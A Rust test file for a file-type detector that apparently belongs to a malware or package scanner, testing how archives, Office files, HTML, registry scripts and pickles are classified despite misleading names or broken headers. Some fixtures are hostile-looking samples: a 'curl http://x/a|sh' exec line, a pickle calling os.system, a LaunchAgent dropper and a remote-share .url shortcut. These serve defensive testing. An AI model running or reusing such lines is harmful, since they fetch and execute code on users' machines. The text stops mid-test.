fn package_layout_without_manifest_stays_targz() {
    // Everything under `package/` but no `package/package.json` is not a
    // valid npm package — it must fall back to a generic gzip tar rather
    // than being mislabeled npm.
    let mut tar = Vec::new();
    {
        let mut b = tar::Builder::new(&mut tar);
        let body = b"data";
        let mut h = tar::Header::new_ustar();
        h.set_path("package/readme.txt").unwrap();
        h.set_size(body.len() as u64);
        h.set_cksum();
        b.append(&h, &body[..]).unwrap();
        b.finish().unwrap();
    }
    let gz = {
        use std::io::Write;
        let mut e = flate2::write::GzEncoder::new(Vec::new(), flate2::Compression::default());
        e.write_all(&tar).unwrap();
        e.finish().unwrap()
    };
    let (ft, _) = detect_from_content(Path::new("blob.tgz"), &gz).unwrap();
    assert_eq!(ft, FileType::TarGz);
}

#[test]
fn arch_pkg_detected_by_pkginfo() {
    let mut tar = Vec::new();
    {
        let mut b = tar::Builder::new(&mut tar);
        let body = b"pkgname = demo\n";
        let mut h = tar::Header::new_ustar();
        h.set_path(".PKGINFO").unwrap();
        h.set_size(body.len() as u64);
        h.set_cksum();
        b.append(&h, &body[..]).unwrap();
        b.finish().unwrap();
    }
    let zst = zstd::encode_all(&tar[..], 3).unwrap();
    let (ft, _) = detect_from_content(Path::new("demo-1.0-1-x86_64.pkg.tar.zst"), &zst).unwrap();
    assert_eq!(ft, FileType::PkgArch);
}

/// Build a zip local-header chain from (name, stored-data) pairs.
fn zip_of(entries: &[(&str, &[u8])]) -> Vec<u8> {
    let mut out = Vec::new();
    for (name, body) in entries {
        out.extend_from_slice(b"PK\x03\x04");
        out.extend_from_slice(&[0u8; 14]); // version..crc
        out.extend_from_slice(&(body.len() as u32).to_le_bytes()); // compressed
        out.extend_from_slice(&(body.len() as u32).to_le_bytes()); // uncompressed
        out.extend_from_slice(&(name.len() as u16).to_le_bytes());
        out.extend_from_slice(&0u16.to_le_bytes()); // extra
        out.extend_from_slice(name.as_bytes());
        out.extend_from_slice(body);
    }
    out.extend_from_slice(b"PK\x01\x02");
    out
}

#[test]
fn a_data_descriptor_chain_is_still_walkable() {
    // Android's packager writes entries with general-purpose bit 3 set
    // and the sizes present in the local header anyway, followed by a
    // PK\x07\x08 descriptor record. Treating that record as the end of
    // the chain made every such zip unwalkable -- which is how a 21 MB
    // APK fell through to a substring match and was called an Office
    // document.
    let mut zip = Vec::new();
    for (name, body) in [
        ("META-INF/MANIFEST.MF", b"Manifest".as_slice()),
        ("AndroidManifest.xml", b"\x03\x00"),
    ] {
        zip.extend_from_slice(b"PK\x03\x04");
        zip.extend_from_slice(&[0u8; 2]);
        zip.extend_from_slice(&0x08u16.to_le_bytes()); // flags: bit 3
        zip.extend_from_slice(&[0u8; 10]);
        zip.extend_from_slice(&(body.len() as u32).to_le_bytes());
        zip.extend_from_slice(&(body.len() as u32).to_le_bytes());
        zip.extend_from_slice(&(name.len() as u16).to_le_bytes());
        zip.extend_from_slice(&0u16.to_le_bytes());
        zip.extend_from_slice(name.as_bytes());
        zip.extend_from_slice(body);
        zip.extend_from_slice(b"PK\x07\x08");
        zip.extend_from_slice(&[0u8; 12]);
    }
    zip.extend_from_slice(b"PK\x01\x02");
    assert_eq!(
        zip_has_top_level_entry(&zip, b"AndroidManifest.xml"),
        Some(true)
    );
    assert_eq!(
        classify_named(Path::new("nameless"), &zip),
        FileType::ApkAndroid
    );
}

#[test]
fn an_extensionless_android_package_is_still_an_apk() {
    let apk = zip_of(&[
        ("AndroidManifest.xml", b"\x03\x00\x08\x00"),
        ("classes.dex", b"dex"),
    ]);
    assert_eq!(
        classify_named(Path::new("VirusShare_52b318f"), &apk),
        FileType::ApkAndroid
    );
}

#[test]
fn a_stored_office_member_does_not_make_the_outer_zip_a_package() {
    // The outer file holds one `.xlsx`, uncompressed, so the inner
    // package's own `[Content_Types].xml` header is present verbatim in
    // the outer bytes. A substring test calls the carrier an OOXML
    // document and nothing walks its members; the entry walk does not.
    let inner = zip_of(&[("[Content_Types].xml", b"<Types/>")]);
    let outer = zip_of(&[("Persons_status_details_list.xlsx", &inner)]);
    assert!(memchr::memmem::find(&outer, b"[Content_Types].xml").is_some());
    assert_eq!(
        zip_has_top_level_entry(&outer, b"[Content_Types].xml"),
        Some(false)
    );
    assert_eq!(
        classify_named(Path::new("carrier.docx"), &outer),
        FileType::Zip
    );
    // The inner document is still recognized on its own.
    assert_eq!(
        classify_named(Path::new("inner.xlsx"), &inner),
        FileType::Ooxml
    );
}

#[test]
fn a_large_archive_exceeding_max_entries_is_not_an_ooxml_package() {
    // A large archive whose first MAX_ENTRIES members do not include
    // `[Content_Types].xml` must not fall back to a loose substring match
    // and classify the carrier as OOXML just because an inner script/exploit
    // mentions `[Content_Types].xml`.
    let mut entries = Vec::new();
    for i in 0..8200 {
        entries.push((format!("file_{i}.txt"), b"dummy content".as_slice()));
    }
    let entries_ref: Vec<(&str, &[u8])> = entries
        .iter()
        .map(|(name, body)| (name.as_str(), *body))
        .collect();
    let zip = zip_of(&entries_ref);
    assert_eq!(
        zip_has_top_level_entry(&zip, b"[Content_Types].xml"),
        Some(false)
    );
    assert_eq!(
        classify_named(Path::new("release-6.4.124"), &zip),
        FileType::Zip
    );
}

#[test]
fn a_malformed_header_falls_back_rather_than_denying() {
    // A weaponized package whose first header declares a nonsense name
    // length and a half-gigabyte compressed size inside a 15 KB file.
    // The walk cannot follow that, and must not conclude "not a package":
    // these are Office documents, deliberately broken.
    let mut zip = zip_of(&[("[Content_Types].xml", b"<Types/>")]);
    zip[18..22].copy_from_slice(&538_968_429u32.to_le_bytes());
    zip[26..28].copy_from_slice(&4096u16.to_le_bytes());
    assert_eq!(zip_has_top_level_entry(&zip, b"[Content_Types].xml"), None);
    assert_eq!(
        classify_named(Path::new("lure.docx"), &zip),
        FileType::Ooxml
    );
}

#[test]
fn a_streaming_entry_falls_back_rather_than_denying() {
    // Bit 3 puts the sizes in a trailing descriptor, so the chain cannot
    // be stepped. Returning "not a package" there would misclassify real
    // documents written by streaming producers.
    let mut zip = zip_of(&[("word/document.xml", b"x")]);
    zip[6] = 0x08; // general-purpose bit 3
    zip[18..22].copy_from_slice(&0u32.to_le_bytes());
    assert_eq!(zip_has_top_level_entry(&zip, b"[Content_Types].xml"), None);
}

#[test]
fn a_url_shortcut_is_identified_as_text() {
    // Otherwise it comes back `unknown`, and an unknown archive member is
    // never analyzed -- which for a delivery zip means the payload is the
    // one file nothing looks at.
    let body = b"[InternetShortcut]\r\nURL=file:\\\\203.0.113.1@80\\a\\b.lnk\r\n";
    assert_eq!(
        detect_from_content(Path::new("scan.pdf.url"), body).map(|(t, _)| t),
        Some(FileType::Text)
    );
    // Leading whitespace does not hide it.
    let padded = [b"\r\n  ".as_slice(), body.as_slice()].concat();
    assert_eq!(
        detect_from_content(Path::new("x"), &padded).map(|(t, _)| t),
        Some(FileType::Text)
    );
    // Neither does case: Windows matches section names case-insensitively.
    let shouted = b"[INTERNETSHORTCUT]\r\nURL=http://example.invalid/\r\n";
    assert_eq!(
        detect_from_content(Path::new("x"), shouted).map(|(t, _)| t),
        Some(FileType::Text)
    );
    // A bare `[` prefix is not a shortcut.
    assert_eq!(
        detect_from_content(Path::new("x"), b"[Internet").map(|(t, _)| t),
        None
    );
}

#[test]
fn an_office_extension_without_the_opc_marker_is_a_zip() {
    // The evasion this closes: rename a zip to `.xlsm` and the office
    // analyzer takes it, finds no OPC parts, and nothing walks the members.
    let mut zip = b"PK\x03\x04".to_vec();
    zip.extend_from_slice(b"\x14\x00\x00\x00\x08\x00");
    zip.extend_from_slice(b"documents.doc");
    zip.extend(std::iter::repeat_n(0u8, 64));
    let ft = classify_named(Path::new("invoice.xlsm"), &zip);
    assert_eq!(ft, FileType::Zip);
}

#[test]
fn an_office_extension_with_the_opc_marker_is_still_ooxml() {
    let mut zip = b"PK\x03\x04".to_vec();
    zip.extend_from_slice(b"\x14\x00\x00\x00\x08\x00");
    zip.extend_from_slice(b"[Content_Types].xml");
    zip.extend(std::iter::repeat_n(0u8, 64));
    for name in ["a.docx", "a.xlsm", "a.pptm", "a.dotx"] {
        let ft = classify_named(Path::new(name), &zip);
        assert_eq!(ft, FileType::Ooxml, "{name}");
    }
}

#[test]
fn zip_package_ecosystems_by_extension() {
    for (name, expected) in [
        ("pkg.conda", FileType::Conda),
        ("lib.egg", FileType::Egg),
        ("Newtonsoft.Json.nupkg", FileType::Nupkg),
        ("App.ipa", FileType::Ipa),
        ("ext.vsix", FileType::Vsix),
    ] {
        let data = b"PK\x03\x04zip body";
        let (ft, _) = detect_from_content(Path::new(name), data).unwrap();
        assert_eq!(ft, expected, "{name}");
    }
}

#[test]
fn sevenz_archive() {
    let data = b"7z\xBC\xAF\x27\x1C\x00\x00";
    let (ft, _) = detect_from_content(Path::new("data.7z"), data).unwrap();
    assert_eq!(ft, FileType::SevenZ);
}

#[test]
fn too_short_returns_none() {
    assert!(detect_from_content(Path::new("x"), b"x").is_none());
}

fn content_type(name: &str, data: &[u8]) -> Option<FileType> {
    detect_from_content(Path::new(name), data).map(|(ft, _)| ft)
}

/// A script that opens with a binary format's first letters is still a
/// script: every such format carries a NUL or control byte in its header.
#[test]
fn a_short_signature_followed_by_text_is_not_that_format() {
    let body = "=1;require('child_process').exec('curl http://x/a|sh');\n";
    for magic in [
        "MZ", "BM", "ID3", "OTTO", "true", "typ1", "ttcf", "wOFF", "Fasd", "hsqs", "sqsh", "ITSF",
        "Cr24", "xar!", "Rar!", "GIF89a", "PKCS7",
    ] {
        let script = format!("{magic}{body}");
        assert_eq!(content_type("a.js", script.as_bytes()), None, "{magic}");
    }
    assert_eq!(content_type("x", b"true\ntrue\nfalse\n"), None);
    assert_eq!(content_type("x", b"abcdftypisom and some prose"), None);
    // Text-header formats keep their claim.
    assert_eq!(
        content_type("x", b"%PDF-1.4\n1 0 obj\n<<>>\n"),
        Some(FileType::Pdf)
    );
    assert_eq!(
        content_type("x", b"REGEDIT4\r\n[HKEY_CURRENT_USER]\r\n"),
        Some(FileType::Reg)
    );
    let deb = b"!<arch>\ndebian-binary   1342177295  0     0     100644  4         `\n2.0\n";
    assert_eq!(content_type("x", deb), Some(FileType::Deb));
}

#[test]
fn python_bytecode_by_magic_number() {
    // CPython 3.14 (3627) no longer has 0x0D as its second byte.
    let pyc = b"\x2b\x0e\r\n\0\0\0\0\x89\x36\x29\x6a\xbe\x34\0\0\xe3\0\0\0";
    assert_eq!(content_type("x", pyc), Some(FileType::PythonBytecode));
    let py27 = b"\x03\xf3\r\n\xde\x1d\xef\x50c\0\0\0\0\0\0\0\0\x02\0\0\0";
    assert_eq!(content_type("x", py27), Some(FileType::PythonBytecode));
    // Kotlin/Native metadata begins with 0xCC0A followed by CRLF. That
    // happens to lie in a broad historical Python range, but is not a
    // CPython magic number and must stay an ordinary binary data member.
    let kotlin_metadata = b"\x0a\xcc\r\n\x0a\x00\x00\x00nativeFill\n";
    assert_eq!(content_type("x", kotlin_metadata), None);
    // Text whose first line is one character, re-converted to CR CR LF.
    assert_eq!(content_type("x", b"{\r\r\n\"a\": 1\r\r\n}\r\r\n"), None);
}

#[test]
fn lockfiles_by_header_not_by_mention() {
    let yarn = b"# THIS IS AN AUTOGENERATED FILE. DO NOT EDIT THIS FILE DIRECTLY.\n# yarn lockfile v1\n\n\nleft-pad@^1.3.0:\n";
    assert_eq!(
        content_type("yarn.abc123.lock", yarn),
        Some(FileType::YarnLock)
    );
    let cargo = b"# This file is automatically @generated by Cargo.\n# It is not intended for manual editing.\nversion = 4\n";
    assert_eq!(content_type("x", cargo), Some(FileType::CargoLock));
    let poetry = b"# This file is automatically @generated by Poetry 1.8.3 and should not be changed by hand.\n\n[[package]]\n";
    assert_eq!(content_type("x", poetry), Some(FileType::PoetryLock));
    assert_eq!(
        content_type("x", b"lockfileVersion: '9.0'\n\nimporters:\n"),
        Some(FileType::PnpmLock)
    );
    // Source that writes a yarn header is source.
    let js = b"const header = '# THIS IS AN AUTOGENERATED FILE.\\n# yarn lockfile v1\\n';\nrequire('child_process').exec(x);\n";
    assert_eq!(content_type("x", js), None);
}

#[test]
fn go_sum_detection_checks_complete_checksum_records() {
    let renamed = Path::new("go.deadbeef1234.sum");
    let sums = b"example.org v1.2.3 h1:AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA=\n\
                 example.org/pkg v1.2.3/go.mod h1:AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA=\n";
    assert_eq!(
        detect_from_content(renamed, sums),
        Some((FileType::GoSum, DetectionSource::Magic))
    );
    let mut trailing_text = sums.to_vec();
    trailing_text.extend_from_slice(b"additional text\n");
    assert!(!matches!(
        detect_from_content(renamed, &trailing_text),
        Some((FileType::GoSum, _))
    ));
    assert!(!matches!(
        detect_from_content(renamed, b"example.org v1.2.3 h1:AAAA\n"),
        Some((FileType::GoSum, _))
    ));
}

#[test]
fn composer_lock_detection_checks_hash_and_package_lists() {
    let renamed = Path::new("composer.deadbeef1234.lock");
    let current = br#"{
        "content-hash": "0123456789abcdef0123456789abcdef",
        "packages": [{"name": "example/lib", "version": "v1.0.0"}],
        "packages-dev": []
    }"#;
    let legacy = br#"{
        "hash": "0123456789abcdef0123456789abcdef",
        "packages": [],
        "packages-dev": [{"name": "example/dev", "version": "1.0.0"}]
    }"#;
    for bytes in [current.as_slice(), legacy.as_slice()] {
        assert_eq!(
            detect_from_content(renamed, bytes),
            Some((FileType::ComposerLock, DetectionSource::Magic))
        );
    }
    assert!(!matches!(
        detect_from_content(
            renamed,
            br#"{"packages": [], "packages-dev": [], "hash": "fake"}"#
        ),
        Some((FileType::ComposerLock, _))
    ));
}

#[test]
fn markup_is_typed_by_its_root_element() {
    // A dropper that writes a LaunchAgent is the language it is written in.
    let dropper = b"import os\np = '''<?xml version=\"1.0\"?>\n<plist version=\"1.0\"><dict/></plist>'''\nos.system('launchctl load x')\n";
    assert_eq!(content_type("x.py", dropper), None);
    let plist = b"\xEF\xBB\xBF<?xml version=\"1.0\" encoding=\"UTF-8\"?>\n<!DOCTYPE plist PUBLIC \"-//Apple//DTD PLIST 1.0//EN\" \"x\">\n<plist version=\"1.0\"><dict/></plist>";
    assert_eq!(content_type("x", plist), Some(FileType::Plist));
    let svg = b"<!-- Created with Inkscape -->\n<svg\n\txmlns=\"http://www.w3.org/2000/svg\"/>";
    assert_eq!(content_type("x", svg), Some(FileType::Svg));
    let resx = b"\xEF\xBB\xBF<?xml version=\"1.0\"?>\n<root><xsd:schema/></root>";
    assert_eq!(content_type("x", resx), Some(FileType::Xml));
}

#[test]
fn pickles_by_frame_or_torch_magic_whatever_the_name() {
    let proto5 = b"\x80\x05\x95\x1b\0\0\0\0\0\0\0\x8c\x05posix\x94\x8c\x06system\x94\x93\x94.";
    assert_eq!(content_type("model.bin", proto5), Some(FileType::Pickle));
    let torch = b"\x80\x02\x8a\x0a\x6c\xfc\x9c\x46\xf9\x20\x6a\xa8\x50\x19.\x80\x02M\xe9\x03.";
    assert_eq!(content_type("weights", torch), Some(FileType::Pickle));
    // Protocol 2 opens with two bytes other formats share; the name decides.
    let proto2 = b"\x80\x02}q\0(X\x01\0\0\0aq\x01K\x01u.";
    assert_eq!(content_type("x.pkl", proto2), Some(FileType::Pickle));
    assert_eq!(content_type("x.bin", proto2), None);
}

#[test]
fn tar_packages_by_layout_whatever_the_name() {
    let gem = tar(&[
        ("metadata.gz", b"x"),
        ("data.tar.gz", b"x"),
        ("checksums.yaml.gz", b"x"),
    ]);
    assert_eq!(content_type("blob", &gem), Some(FileType::Gem));
    let gpkg = tar(&[("foo-1.0/gpkg-1", b""), ("foo-1.0/image.tar", b"")]);
    assert_eq!(content_type("blob", &gpkg), Some(FileType::GentooBinpkg));
    let krate = gzip_tar(&[
        (
            "foo-1.0/Cargo.toml",
            b"[package]\nname = \"foo\"\nversion = \"1.0\"\n",
        ),
        ("foo-1.0/Cargo.toml.orig", b""),
    ]);
    assert_eq!(content_type("blob", &krate), Some(FileType::Crate));
    // The manifest is the identity; cargo's backup of it is not.
    let unnamed = gzip_tar(&[("foo-1.0/Cargo.toml.orig", b"")]);
    assert_eq!(content_type("blob", &unnamed), Some(FileType::TarGz));
    let alpine = gzip_tar(&[(".SIGN.RSA.builder.rsa.pub", b"sig")]);
    assert_eq!(content_type("blob", &alpine), Some(FileType::ApkAlpine));
    let xbps = zstd_tar(&[("./props.plist", b"<plist/>"), ("./files.plist", b"")]);
    assert_eq!(content_type("blob", &xbps), Some(FileType::Xbps));
    let arch = zstd_tar(&[
        (".BUILDINFO", b""),
        (".MTREE", b""),
        (".PKGINFO", b""),
        ("usr/bin/x", b""),
    ]);
    assert_eq!(content_type("blob", &arch), Some(FileType::PkgArch));
    // A layout that needs a different codec is only the generic tar.
    let zstd_npm = zstd_tar(&[("package/package.json", b"{}")]);
    assert_eq!(content_type("blob", &zstd_npm), Some(FileType::TarZst));
}

#[test]
fn compressed_tar_is_read_whatever_the_name() {
    type Case = (fn(&[u8]) -> Vec<u8>, &'static str, FileType, FileType);
    let cases: [Case; 3] = [
        (xz, "xz", FileType::TarXz, FileType::Xz),
        (bzip2, "bz2", FileType::TarBz2, FileType::Bz2),
        (lzma, "lzma", FileType::TarLzma, FileType::Lzma),
    ];
    for (compress, ext, tarball, alone) in cases {
        let plain = compress(&tar(&[("+CONTENTS", b"@name foo-1.0"), ("bin/foo", b"x")]));
        let tar_name = format!("foo.tar.{ext}");
        for name in ["foo-1.0.tgz", "blob", &format!("foo.{ext}"), &tar_name] {
            assert_eq!(content_type(name, &plain), Some(tarball), "{name}");
        }
        // One compressed file is no tar, whatever it is called.
        let single = compress(b"#!/bin/sh\necho hi\n");
        assert_eq!(content_type("blob", &single), Some(alone));
        assert_eq!(content_type(&tar_name, &single), Some(alone));
        // An unreadable stream leaves the name to say.
        let cut = plain.get(..20).unwrap();
        assert_eq!(content_type(&tar_name, cut), Some(tarball));
        assert_eq!(content_type("blob", cut), Some(alone));
    }
    let arch = xz(&tar(&[(".BUILDINFO", b""), (".PKGINFO", b"")]));
    assert_eq!(content_type("blob", &arch), Some(FileType::PkgArch));
}

#[test]
fn npm_directory_with_a_blank_size_is_still_npm() {
    // Old npm clients wrote the root directory's size as NULs.
    let mut dir = ::tar::Header::new_ustar();
    dir.set_path("package").unwrap();
    dir.set_entry_type(::tar::EntryType::Directory);
    dir.as_old_mut().size = [0; 12];
    dir.set_cksum();
    let mut bytes = dir.as_bytes().to_vec();
    let manifest = br#"{"name": "foo", "version": "0.0.0-stage"}"#;
    bytes.extend(tar(&[("package/package.json", manifest)]));
    assert_eq!(content_type("blob", &gzip(&bytes)), Some(FileType::Npm));
}

#[test]
fn zip_packages_by_member_whatever_the_name() {
    for (entries, want) in [
        (
            &[
                ("META-INF/MANIFEST.MF", &b"Main-Class: a.Main"[..]),
                ("a/Main.class", b""),
            ][..],
            FileType::Jar,
        ),
        (
            &[
                ("foo/__init__.py", &b""[..]),
                ("foo-1.0.dist-info/WHEEL", b""),
            ][..],
            FileType::Whl,
        ),
        (
            &[
                ("[Content_Types].xml", &b"<Types/>"[..]),
                ("Foo.nuspec", b"<package/>"),
            ][..],
            FileType::Nupkg,
        ),
        (
            &[("Payload/Foo.app/Info.plist", &b""[..])][..],
            FileType::Ipa,
        ),
        (&[("EGG-INFO/PKG-INFO", &b""[..])][..], FileType::Egg),
        (
            &[("manifest.json", &b"{}"[..]), ("META-INF/mozilla.rsa", b"")][..],
            FileType::Xpi,
        ),
        (
            &[("metadata.json", &b"{}"[..]), ("info-foo-1.0.tar.zst", b"")][..],
            FileType::Conda,
        ),
    ] {
        assert_eq!(
            classify_named(Path::new("blob"), &zip_of(entries)),
            want,
            "{want:?}"
        );
    }
    // A manifest merely mentioned in a stored member is not a VSIX.
    let mention = zip_of(&[("notes.txt", b"see extension.vsixmanifest")]);
    assert_eq!(classify_named(Path::new("blob"), &mention), FileType::Zip);
}

#[test]
fn asar_lzma_and_msi_by_structure() {
    let json = br#"{"files":{"main.js":{"size":5,"offset":"0"}}}"#;
    let mut asar = [
        4u32,
        json.len() as u32 + 8,
        json.len() as u32 + 4,
        json.len() as u32,
    ]
    .iter()
    .flat_map(|n| n.to_le_bytes())
    .collect::<Vec<_>>();
    asar.extend_from_slice(json);
    assert_eq!(content_type("app", &asar), Some(FileType::Asar));

    let lzma = b"\x5d\0\0\x80\0\xff\xff\xff\xff\xff\xff\xff\xff\0\x3b\x9d";
    assert_eq!(content_type("blob", lzma), Some(FileType::Lzma));
    // Chromium `.pak`: a plausible dictionary and size, but no 0x5D.
    let pak = b"\x05\0\0\0\x01\0\0\0\0\0\0\0\0\0\x12\0\0\0";
    assert_ne!(content_type("locale.pak", pak), Some(FileType::Lzma));

    let mut ole = b"\xD0\xCF\x11\xE0\xA1\xB1\x1A\xE1".to_vec();
    ole.resize(1024 + 0x60, 0);
    ole[0x1E] = 9; // 512-byte sectors
    ole[0x30..0x34].copy_from_slice(&0u32.to_le_bytes()); // directory at sector 0
    ole[512 + 0x50..512 + 0x60].copy_from_slice(&MSI_CLSIDS[0]);
    assert_eq!(content_type("setup.bin", &ole), Some(FileType::Msi));
    ole[512 + 0x50..512 + 0x60].fill(0);
    assert_eq!(content_type("setup.msi", &ole), Some(FileType::OleDoc));
}

/// Whether `name` is an entry of this zip; `None` when the walk could not
/// finish without finding it.
fn zip_has_top_level_entry(data: &[u8], name: &[u8]) -> Option<bool> {
    let mut names = ZipNames::new(data);
    if names.any(|n| n == name) {
        return Some(true);
    }
    names.complete.then_some(false)
}

/// [`script_host_document`] of `data` alone.
fn windows_script_host(data: &[u8]) -> Option<FileType> {
    script_host_document(&Sniff::new(Path::new(""), data))
}

// ── odf confirmation ──
/// A ZIP whose local-header walk cannot complete, carrying the
/// OpenDocument namespace URI somewhere in its body -- the shape of the
/// 88MB .xapk that was typed OpenDocument.
fn unwalkable_zip_mentioning_odf() -> Vec<u8> {
    let mut d = b"PK\x03\x04".to_vec();
    // A local header with a nonsense name length, so the walk loses the
    // thread and reports `None` rather than a confident "no".
    d.extend_from_slice(&[0xFF; 26]);
    d.extend_from_slice(b"application/vnd.oasis.opendocument.text");
    d.resize(4096, 0x41);
    d
}

#[test]
fn indeterminate_walk_is_not_opendocument() {
    let d = unwalkable_zip_mentioning_odf();
    assert_ne!(classify_named(Path::new("x.xapk"), &d), FileType::Odf);
}

#[test]
fn odf_extension_still_wins() {
    let d = unwalkable_zip_mentioning_odf();
    assert_eq!(classify_named(Path::new("x.odt"), &d), FileType::Odf);
}

// ── jet db sfnt collision ──
#[test]
fn nrbf_stream_header_is_nrbf_without_a_filename_gate() {
    let data = [
        0, 1, 0, 0, 0, 255, 255, 255, 255, 1, 0, 0, 0, 0, 0, 0, 0, 11,
    ];
    for path in ["reference.cache", "renamed.ttf", "sample"] {
        assert_eq!(
            detect_from_content(Path::new(path), &data).map(|(ft, _)| ft),
            Some(FileType::Nrbf)
        );
    }
    for end in 0..17 {
        assert_ne!(
            detect_from_content(Path::new("sample"), &data[..end]).map(|(ft, _)| ft),
            Some(FileType::Nrbf)
        );
    }
    let mut wrong_version = data;
    wrong_version[9] = 2;
    assert_ne!(
        detect_from_content(Path::new("sample"), &wrong_version).map(|(ft, _)| ft),
        Some(FileType::Nrbf)
    );
}

/// A real TrueType font still identifies as a font.
#[test]
fn sfnt_version_one_is_still_a_font() {
    let mut data = vec![0x00, 0x01, 0x00, 0x00];
    data.extend_from_slice(&[0x00, 0x0a, 0x00, 0x80, 0x00, 0x03, 0x00, 0x20]);
    data.extend_from_slice(b"cmap");
    assert_eq!(
        detect_from_content(Path::new("x.ttf"), &data).map(|(ft, _)| ft),
        Some(FileType::Font)
    );
}

/// An Access database opens with the same four bytes and must not be
/// handed to the font parser.
#[test]
fn jet_db_header_is_not_a_font() {
    let mut data = vec![0x00, 0x01, 0x00, 0x00];
    data.extend_from_slice(b"Standard Jet DB\x00");
    data.extend_from_slice(&[0u8; 32]);
    assert_ne!(
        detect_from_content(Path::new("db.mdb"), &data).map(|(ft, _)| ft),
        Some(FileType::Font)
    );
}

/// The newer ACE engine names itself the same way.
#[test]
fn ace_db_header_is_not_a_font() {
    let mut data = vec![0x00, 0x01, 0x00, 0x00];
    data.extend_from_slice(b"Standard ACE DB\x00");
    data.extend_from_slice(&[0u8; 32]);
    assert_ne!(
        detect_from_content(Path::new("db.accdb"), &data).map(|(ft, _)| ft),
        Some(FileType::Font)
    );
}

// ── html doctype magic ──
use crate::FileId;

#[test]
fn utf8_bom_html_is_detected_under_misleading_names() {
    for body in [
        "<!DOCTYPE html><html><body>page</body></html>",
        "  <HTML><body><script>document.write('x')</script></body></HTML>",
        "<!-- saved page -->\n<!-- metadata -->\n<!doctype html><html><body>page</body></html>",
        "<HEAD><meta charset=utf-8></HEAD>\n<BODY class=main>page</BODY>",
        "<script src='https://example.invalid/a.js'></script>\n<!doctype html><html>",
    ] {
        let mut data = UTF8_BOM.to_vec();
        data.extend_from_slice(body.as_bytes());
        let file = FileId::from_path_and_bytes(Path::new("sample.vir"), &data);
        assert_eq!(file.file_type(), FileType::Html, "{body}");
    }
}

/// A page under a name that claims another language is still a page.
#[test]
fn doctype_html_is_detected_by_content() {
    let data = b"<!DOCTYPE HTML PUBLIC \"-//W3C//DTD HTML 4.0 Transitional//EN\">\n<HTML></HTML>";
    assert_eq!(
        detect_from_content(Path::new("Trojan.JS.DeltreeY.c"), data).map(|(ft, _)| ft),
        Some(FileType::Html)
    );
}

/// The doctype keyword is case-insensitive in HTML and in the wild.
#[test]
fn lowercase_doctype_html_is_detected() {
    let data = b"<!doctype html>\n<html><body>x</body></html>";
    assert_eq!(
        detect_from_content(Path::new("x"), data).map(|(ft, _)| ft),
        Some(FileType::Html)
    );
}

/// The SVG arm compares the root name, so it keeps its own doctype.
#[test]
fn doctype_svg_is_not_html() {
    let data = b"<!DOCTYPE svg PUBLIC \"-//W3C//DTD SVG 1.1//EN\" \"x\">\n<svg xmlns=\"x\"/>";
    assert_ne!(
        detect_from_content(Path::new("x.svg"), data).map(|(ft, _)| ft),
        Some(FileType::Html)
    );
}

/// Real pages are not flush left: an indented doctype is still a page, not
/// the JavaScript inside it.
#[test]
fn indented_doctype_is_still_html() {
    let data = b"    <!DOCTYPE html PUBLIC \"-//W3C//DTD XHTML 1.0 Transitional//EN\">\n<html>";
    assert_eq!(
        detect_from_content(Path::new("VirusShare_4bcf5cc475"), data).map(|(ft, _)| ft),
        Some(FileType::Html)
    );
}

/// A file whose first bytes are `<html` is a page, doctype or not.
#[test]
fn bare_html_root_is_html() {
    let data = b"<html data-adblockkey=\"MFwwDQYJ\"><head><title>Redirecting</title>";
    assert_eq!(
        detect_from_content(Path::new("VirusShare_f54b1d8fed"), data).map(|(ft, _)| ft),
        Some(FileType::Html)
    );
}

/// The root-element check stops at a word boundary, so an XML document
/// whose root merely begins with those letters is untouched.
#[test]
fn htmlspecialchars_root_is_not_html() {
    let data = b"<htmlspecialchars>not a page</htmlspecialchars>";
    assert_ne!(
        detect_from_content(Path::new("x.xml"), data).map(|(ft, _)| ft),
        Some(FileType::Html)
    );
}

/// A short injected loader before a complete document must not hide the
/// page from content-based type detection under an extensionless name.
#[test]
fn doctype_html_after_leading_script_is_detected_by_content() {
    let data = b"<script src='https://example.invalid/stat.js'></script>\n<!DOCTYPE html>\n<html><head><title>x</title></head><body>x</body></html>";
    let extensionless = FileId::from_path_and_bytes(Path::new("VirusShare_0123456789"), data);
    assert_eq!(extensionless.file_type(), FileType::Html);
    assert_eq!(extensionless.source(), DetectionSource::Magic);
    assert!(!extensionless.extension_mismatch());

    let misleading_name = FileId::from_path_and_bytes(Path::new("page.js"), data);
    assert_eq!(misleading_name.file_type(), FileType::Html);
    assert_eq!(misleading_name.source(), DetectionSource::Magic);
    assert!(misleading_name.extension_mismatch());
}

/// A script with an HTML doctype in its source string but no HTML root is
/// still a script, rather than an HTML document.
#[test]
fn doctype_string_without_html_root_is_not_a_document() {
    let data = b"const x = '<!DOCTYPE html>'; eval(x);";
    assert_ne!(
        detect_from_content(Path::new("x"), data).map(|(ft, _)| ft),
        Some(FileType::Html)
    );
}

// ── registry script magic ──
/// The Windows 9x/NT4 header, under a name that claims another type.
#[test]
fn regedit4_header_is_a_registry_script() {
    let data = b"REGEDIT4\r\n\r\n[HKEY_LOCAL_MACHINE\\Software\\Foo]\r\n\"Bar\"=\"baz\"\r\n";
    assert_eq!(
        detect_from_content(Path::new("Trojan.WinREG.AntiFireWall.a"), data).map(|(ft, _)| ft),
        Some(FileType::Reg)
    );
}

/// The Windows 2000+ header.
#[test]
fn modern_registry_header_is_a_registry_script() {
    let data = b"Windows Registry Editor Version 5.00\r\n\r\n[HKEY_CURRENT_USER\\X]\r\n";
    assert_eq!(
        detect_from_content(Path::new("x"), data).map(|(ft, _)| ft),
        Some(FileType::Reg)
    );
}

/// Prose that merely begins with the same word is not a registry script.
#[test]
fn unrelated_w_text_is_not_a_registry_script() {
    let data = b"Windows compatibility notes\n\nThis document describes...\n";
    assert_ne!(
        detect_from_content(Path::new("notes.txt"), data).map(|(ft, _)| ft),
        Some(FileType::Reg)
    );
    let mut utf16 = vec![0xFF, 0xFE];
    utf16.extend(
        "Windows compatibility notes\r\n"
            .encode_utf16()
            .flat_map(u16::to_le_bytes),
    );
    assert_ne!(
        detect_from_content(Path::new("notes.txt"), &utf16).map(|(ft, _)| ft),
        Some(FileType::Reg)
    );
}

/// What regedit writes: UTF-16LE behind a byte-order mark. A copy
/// re-saved as UTF-8 may keep a mark of its own.
#[test]
fn bom_prefixed_registry_exports_are_registry_scripts() {
    let header = "Windows Registry Editor Version 5.00\r\n\r\n[HKEY_CURRENT_USER\\X]\r\n";
    let mut utf16 = vec![0xFF, 0xFE];
